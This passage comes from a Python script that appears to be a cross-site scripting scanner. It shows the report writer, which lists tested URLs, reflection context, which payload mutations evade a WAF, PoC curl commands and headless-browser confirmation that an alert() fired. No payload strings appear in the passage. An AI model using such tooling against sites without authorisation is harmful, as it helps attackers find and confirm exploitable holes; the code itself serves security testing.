        "server/WAF did not transform or block it, not by itself that a "
        "browser executed it -- 'browser_confirmed' lines are the ones where "
        "a real headless Chromium actually fired the payload's alert().",
        "=" * 70,
        "",
    ]
    for row in report_rows:
        lines.append(f"URL: {row['url']}")
        lines.append(f"  param={row['param']} method={row['method']} source={row['source']}")
        if "error" in row:
            lines.append(f"  ERROR: {_safe_text(row['error'])}")
            lines.append("")
            continue
        lines.append(f"  context: {row['context']}")
        lines.append(f"  verdict: {row['verdict']}")
        if row.get("chars"):
            lines.append("  char probe: " + ", ".join(f"{c}={v}" for c, v in row["chars"].items()))
        if row.get("confirmed"):
            lines.append(f"  CONFIRMED (evidence: {row['evidence_name']}): "
                          f"{_safe_text(row['evidence_payload'])}")
            lines.append(f"  PoC: {row['poc_curl']}")
            if row.get("browser_confirmed"):
                lines.append(f"  browser-confirmed: alert fired, message={row.get('browser_message')!r}")
            if row.get("screenshot"):
                lines.append(f"  screenshot: {row['screenshot']}")
            if row.get("poc_html"):
                lines.append(f"  standalone PoC page: {row['poc_html']}")
        for m in row.get("mutations", []):
            if "error" in m:
                continue
            tag = "INTACT" if m.get("reflected_intact") else "blocked/modified"
            lines.append(f"    [{tag}] {m['name']}: {_safe_text(m['payload'])}")
        lines.append("")

    out_txt.write_text("\n".join(lines), encoding="utf-8")
    print(f"\nwrote {out_txt}")
    print(f"wrote {out_json}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
